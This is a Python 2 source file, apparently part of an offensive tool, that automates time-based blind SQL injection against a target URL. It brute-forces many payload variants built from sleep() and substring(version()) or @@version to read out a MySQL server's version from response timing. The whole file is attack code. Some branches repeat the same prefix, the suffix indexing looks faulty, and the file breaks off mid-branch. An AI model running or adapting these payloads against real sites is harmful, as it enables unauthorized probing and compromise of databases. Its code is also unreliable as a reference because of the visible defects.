import os
import requests
import Common

delayTm = 3

VerK = Common.NumberKeyboard
VerK += Common.DotKeyboard

mPLst = ['', '--', '%23', '/*', ';%00']

def VersionInj(w):
	Common.LogsResult("-" * 80, w)
	Common.LogsResult("Version Injection", w)
	Common.LogsResult(Common.GetDateTime(), w)

	Common.Clear()
	Common.Logo()
	
	Common.print_yellow("Working to get Version.")

	req = requests.get(w)
	OrgTm = int(req.elapsed.total_seconds())
	AvgTm = delayTm + OrgTm
	
	PldTotal = len(mPLst) * 165

	for p in xrange(1,PldTotal):		
		WkId = p
		bWk = True	
		cPos = 1
		kIdx = 0
		VerRes = ""

		mP, tPayload, oPayload = PayloadData(WkId, cPos, kIdx, AvgTm)

		req = requests.get(w + tPayload + mP)
		PldTm = int(req.elapsed.total_seconds()) 

		if PldTm >= AvgTm:
			while bWk:
				#print " WkId: " +  str(WkId) + " cPos: " +  str(cPos) + " kIdx: " +  str(kIdx) + " VerK[kIdx]: " +  VerK[kIdx]
				mP, tPayload, oPayload = PayloadData(WkId, cPos, kIdx, AvgTm)
				req = requests.get(w + tPayload + oPayload + mP)
				PldTm = int(req.elapsed.total_seconds()) 
				if PldTm >= AvgTm:
					VerRes += VerK[kIdx]
					print str(WkId) + "|" + str(AvgTm) + "|" +  str(PldTm) + "|" +  VerRes
					cPos += 1
					kIdx = -1
				kIdx += 1
				if kIdx == len(VerK):
					bWk = False
				elif VerRes == VerK[0] + VerK[0] + VerK[0]:
					bWk = False
					VerRes = ""

		if VerRes != "":
			VersionResult(WkId, VerRes, w)
			return

	VersionResultNotFound(WkId, w)


def VersionResult(WkId, vr, w):
	Common.LogsResult("["+ str(WkId) + "] Version Result : " + vr, w)
	Common.LogsResult(Common.GetTime(), w)	
	Common.LogsResult("-" * 80, w)
	print "["+ str(WkId) + "] Version Result : " + vr
	
def VersionResultNotFound(WkId, w):
	Common.LogsResult("Not found Version Result.", w)
	Common.LogsResult(Common.GetTime(), w)	
	Common.LogsResult("-" * 80, w)
	print "Not found Version Result."

def PayloadData(WkId, cPos, kIdx, AvgTm):

	if WkId <= (1 * len(mPLst)):
		mP = mPLst[WkId-1]
		tP = "/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (2 * len(mPLst)):
		mP = mPLst[(WkId/2)-1]
		tP = "'/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
	
	elif WkId <= (3 * len(mPLst)):
		mP = mPLst[(WkId/3)-1]
		tP = "\"/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (4 * len(mPLst)):
		mP = mPLst[(WkId/4)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (5 * len(mPLst)):
		mP = mPLst[(WkId/5)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (6 * len(mPLst)):
		mP = mPLst[(WkId/6)-1]
		tP = "\")/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (7 * len(mPLst)):
		mP = mPLst[(WkId/7)-1]
		tP = "+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (8 * len(mPLst)):
		mP = mPLst[(WkId/8)-1]
		tP = "'+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
	
	elif WkId <= (9 * len(mPLst)):
		mP = mPLst[(WkId/9)-1]
		tP = "\"+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (10 * len(mPLst)):
		mP = mPLst[(WkId/10)-1]
		tP = "')+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (11 * len(mPLst)):
		mP = mPLst[(WkId/11)-1]
		tP = "')+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (12 * len(mPLst)):
		mP = mPLst[(WkId/12)-1]
		tP = "\")+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (13 * len(mPLst)):
		mP = mPLst[(WkId/13)-1]
		tP = "/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (14 * len(mPLst)):
		mP = mPLst[(WkId/14)-1]
		tP = "'/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"
	
	elif WkId <= (15 * len(mPLst)):
		mP = mPLst[(WkId/15)-1]
		tP = "\"/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (16 * len(mPLst)):
		mP = mPLst[(WkId/16)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (17 * len(mPLst)):
		mP = mPLst[(WkId/17)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (18 * len(mPLst)):
		mP = mPLst[(WkId/18)-1]
		tP = "\")/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (19 * len(mPLst)):
		mP = mPLst[(WkId/19)-1]
		tP = "and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (20 * len(mPLst)):
		mP = mPLst[(WkId/20)-1]
		tP = "'and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"
	
	elif WkId <= (21 * len(mPLst)):
		mP = mPLst[(WkId/21)-1]
		tP = "\"and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (22 * len(mPLst)):
		mP = mPLst[(WkId/22)-1]
		tP = "')and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (23 * len(mPLst)):
		mP = mPLst[(WkId/23)-1]
		tP = "')and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (24 * len(mPLst)):
		mP = mPLst[(WkId/24)-1]
		tP = "\")and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (25 * len(mPLst)):
		mP = mPLst[(WkId/25)-1]
		tP = "/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (26 * len(mPLst)):
		mP = mPLst[(WkId/26)-1]
		tP = "'/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"
	
	elif WkId <= (27 * len(mPLst)):
		mP = mPLst[(WkId/27)-1]
		tP = "\"/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (28 * len(mPLst)):
		mP = mPLst[(WkId/28)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (29 * len(mPLst)):
		mP = mPLst[(WkId/29)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (30 * len(mPLst)):
		mP = mPLst[(WkId/30)-1]
		tP = "\")/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (31 * len(mPLst)):
		mP = mPLst[(WkId/31)-1]
		tP = "and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (32 * len(mPLst)):
		mP = mPLst[(WkId/32)-1]
		tP = "'and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"
	
	elif WkId <= (33 * len(mPLst)):
		mP = mPLst[(WkId/33)-1]
		tP = "\"and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (34 * len(mPLst)):
		mP = mPLst[(WkId/34)-1]
		tP = "')and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (35 * len(mPLst)):
		mP = mPLst[(WkId/35)-1]
		tP = "')and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (36 * len(mPLst)):
		mP = mPLst[(WkId/36)-1]
		tP = "\")and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (37 * len(mPLst)):
		mP = mPLst[(WkId/37)-1]
		tP = "/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (38 * len(mPLst)):
		mP = mPLst[(WkId/38)-1]
		tP = "'/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
	
	elif WkId <= (39 * len(mPLst)):
		mP = mPLst[(WkId/39)-1]
		tP = "\"/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (40 * len(mPLst)):
		mP = mPLst[(WkId/40)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (41 * len(mPLst)):
		mP = mPLst[(WkId/41)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (42 * len(mPLst)):
		mP = mPLst[(WkId/42)-1]
		tP = "\")/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (43 * len(mPLst)):
		mP = mPLst[(WkId/43)-1]
		tP = "+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (44 * len(mPLst)):
		mP = mPLst[(WkId/44)-1]
		tP = "'+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
	
	elif WkId <= (45 * len(mPLst)):
		mP = mPLst[(WkId/45)-1]
		tP = "\"+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (46 * len(mPLst)):
		mP = mPLst[(WkId/46)-1]
		tP = "')+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (47 * len(mPLst)):
		mP = mPLst[(WkId/47)-1]
		tP = "')+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (48 * len(mPLst)):
		mP = mPLst[(WkId/48)-1]
		tP = "\")+and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+and+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (49 * len(mPLst)):
		mP = mPLst[(WkId/49)-1]
		tP = "/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (50 * len(mPLst)):
		mP = mPLst[(WkId/50)-1]
		tP = "'/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"
	
	elif WkId <= (51 * len(mPLst)):
		mP = mPLst[(WkId/51)-1]
		tP = "\"/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (52 * len(mPLst)):
		mP = mPLst[(WkId/52)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (53 * len(mPLst)):
		mP = mPLst[(WkId/53)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (54 * len(mPLst)):
		mP = mPLst[(WkId/54)-1]
		tP = "\")/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (55 * len(mPLst)):
		mP = mPLst[(WkId/55)-1]
		tP = "and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (56 * len(mPLst)):
		mP = mPLst[(WkId/56)-1]
		tP = "'and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"
	
	elif WkId <= (57 * len(mPLst)):
		mP = mPLst[(WkId/57)-1]
		tP = "\"and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (58 * len(mPLst)):
		mP = mPLst[(WkId/58)-1]
		tP = "')and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (59 * len(mPLst)):
		mP = mPLst[(WkId/59)-1]
		tP = "')and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (60 * len(mPLst)):
		mP = mPLst[(WkId/60)-1]
		tP = "\")and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (61 * len(mPLst)):
		mP = mPLst[(WkId/61)-1]
		tP = "/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (62 * len(mPLst)):
		mP = mPLst[(WkId/62)-1]
		tP = "'/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"
	
	elif WkId <= (63 * len(mPLst)):
		mP = mPLst[(WkId/63)-1]
		tP = "\"/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (64 * len(mPLst)):
		mP = mPLst[(WkId/64)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (65 * len(mPLst)):
		mP = mPLst[(WkId/65)-1]
		tP = "')/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (66 * len(mPLst)):
		mP = mPLst[(WkId/66)-1]
		tP = "\")/**/and/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/and/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (67 * len(mPLst)):
		mP = mPLst[(WkId/67)-1]
		tP = "and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (68 * len(mPLst)):
		mP = mPLst[(WkId/68)-1]
		tP = "'and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"
	
	elif WkId <= (69 * len(mPLst)):
		mP = mPLst[(WkId/69)-1]
		tP = "\"and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (70 * len(mPLst)):
		mP = mPLst[(WkId/70)-1]
		tP = "')and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (71 * len(mPLst)):
		mP = mPLst[(WkId/71)-1]
		tP = "')and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (72 * len(mPLst)):
		mP = mPLst[(WkId/72)-1]
		tP = "\")and+(select+sleep(" + str(AvgTm) + "))" 
		oP = "and+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (73 * len(mPLst)):
		mP = mPLst[(WkId/73)-1]
		tP = "/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (74 * len(mPLst)):
		mP = mPLst[(WkId/74)-1]
		tP = "'/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
	
	elif WkId <= (75 * len(mPLst)):
		mP = mPLst[(WkId/75)-1]
		tP = "\"/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (76 * len(mPLst)):
		mP = mPLst[(WkId/76)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (77 * len(mPLst)):
		mP = mPLst[(WkId/77)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (78 * len(mPLst)):
		mP = mPLst[(WkId/78)-1]
		tP = "\")/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (79 * len(mPLst)):
		mP = mPLst[(WkId/79)-1]
		tP = "+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (80 * len(mPLst)):
		mP = mPLst[(WkId/80)-1]
		tP = "'+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
	
	elif WkId <= (81 * len(mPLst)):
		mP = mPLst[(WkId/81)-1]
		tP = "\"+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (82 * len(mPLst)):
		mP = mPLst[(WkId/82)-1]
		tP = "')+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (83 * len(mPLst)):
		mP = mPLst[(WkId/83)-1]
		tP = "')+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (84 * len(mPLst)):
		mP = mPLst[(WkId/84)-1]
		tP = "\")+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (85 * len(mPLst)):
		mP = mPLst[(WkId/85)-1]
		tP = "/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (86 * len(mPLst)):
		mP = mPLst[(WkId/86)-1]
		tP = "'/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"
	
	elif WkId <= (87 * len(mPLst)):
		mP = mPLst[(WkId/87)-1]
		tP = "\"/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (88 * len(mPLst)):
		mP = mPLst[(WkId/88)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (89 * len(mPLst)):
		mP = mPLst[(WkId/89)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (90 * len(mPLst)):
		mP = mPLst[(WkId/90)-1]
		tP = "\")/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (91 * len(mPLst)):
		mP = mPLst[(WkId/91)-1]
		tP = "&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (92 * len(mPLst)):
		mP = mPLst[(WkId/92)-1]
		tP = "'&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"
	
	elif WkId <= (93 * len(mPLst)):
		mP = mPLst[(WkId/93)-1]
		tP = "\"&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (94 * len(mPLst)):
		mP = mPLst[(WkId/94)-1]
		tP = "')&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (95 * len(mPLst)):
		mP = mPLst[(WkId/95)-1]
		tP = "')&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (96 * len(mPLst)):
		mP = mPLst[(WkId/96)-1]
		tP = "\")&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (97 * len(mPLst)):
		mP = mPLst[(WkId/97)-1]
		tP = "/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (98 * len(mPLst)):
		mP = mPLst[(WkId/98)-1]
		tP = "'/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"
	
	elif WkId <= (99 * len(mPLst)):
		mP = mPLst[(WkId/99)-1]
		tP = "\"/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (100 * len(mPLst)):
		mP = mPLst[(WkId/100)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (101 * len(mPLst)):
		mP = mPLst[(WkId/101)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (102 * len(mPLst)):
		mP = mPLst[(WkId/102)-1]
		tP = "\")/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (103 * len(mPLst)):
		mP = mPLst[(WkId/103)-1]
		tP = "&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (104 * len(mPLst)):
		mP = mPLst[(WkId/104)-1]
		tP = "'&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"
	
	elif WkId <= (105 * len(mPLst)):
		mP = mPLst[(WkId/105)-1]
		tP = "\"&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (106 * len(mPLst)):
		mP = mPLst[(WkId/106)-1]
		tP = "')&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (107 * len(mPLst)):
		mP = mPLst[(WkId/107)-1]
		tP = "')&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (108 * len(mPLst)):
		mP = mPLst[(WkId/108)-1]
		tP = "\")&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(version()," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (109 * len(mPLst)):
		mP = mPLst[(WkId/109)-1]
		tP = "/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (110 * len(mPLst)):
		mP = mPLst[(WkId/110)-1]
		tP = "'/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
	
	elif WkId <= (111 * len(mPLst)):
